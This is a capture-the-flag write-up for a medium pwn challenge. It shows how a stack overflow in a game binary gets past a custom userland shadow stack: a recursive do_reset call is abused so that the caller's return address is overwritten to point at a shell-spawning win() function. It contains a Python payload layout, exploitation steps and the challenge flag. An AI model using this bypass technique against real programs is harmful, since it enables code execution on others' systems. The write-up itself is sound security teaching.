# Revenant

**Category:** Pwn | **Difficulty:** Medium | **Flag:** `MCTF{Wh4t_w4s_th4t_1d3a_t0_Cr3ate_a_userl4nd_sh4dow_st4ck??}`

## TL;DR
A buffer overflow in a game binary is "protected" by a custom userland shadow stack. By triggering a recursive call through the game's "die and restart" feature, we overflow past the inner function's frame into the unprotected caller's frame, bypassing the shadow stack entirely.

## What We're Given
- A binary `game` with full source code
- A custom shadow stack implementation that stores and validates return addresses
- A `win()` function that spawns a shell

```
checksec: No PIE, No canary, Full RELRO, NX enabled
```

## The Vulnerability

**Bug 1: Buffer overflow.** In `play()`, option 1 reads 128 bytes into a 32-byte buffer.

**Bug 2: Unprotected recursive caller.** `do_reset()` calls `play()` recursively but has no shadow stack protection itself.

The shadow stack only validates `play()`'s return address. But the overflow reaches into `do_reset()`'s frame:

```
[inner play's frame]
  rbp+0x08: ret addr → do_reset  (shadow stack checks THIS)
  rbp+0x18: do_reset ret addr    (NOT checked!)
```

We keep the legitimate return address so the shadow stack passes, then overwrite `do_reset`'s return address with `win()`.

## The Exploit

```python
payload = b'0'.ljust(0x30, b'A')      # fill buf up to saved rbp
payload += p64(0x405000)               # fake saved rbp
payload += p64(ret_to_do_reset)        # keep correct ret for shadow stack
payload += p64(0x405000)               # do_reset's saved rbp
payload += p64(win)                    # do_reset returns to win!
```

1. Enter outer `play()`, trigger option 4 for recursion
2. In inner `play()`, trigger option 1 for the overflow
3. Send payload, then exit inner `play()` cleanly
4. Shadow stack check passes → `do_reset` returns to `win()` → shell

## Key Takeaways
- **Userland shadow stacks aren't hardware shadow stacks** — a real CET shadow stack can't be bypassed this way
- **Protection gaps in recursive calls** — the unprotected caller is the weak link
- **Overflow reach matters** — 128 bytes into 32-byte buffer gives 96 bytes of overflow, enough to reach the caller's frame
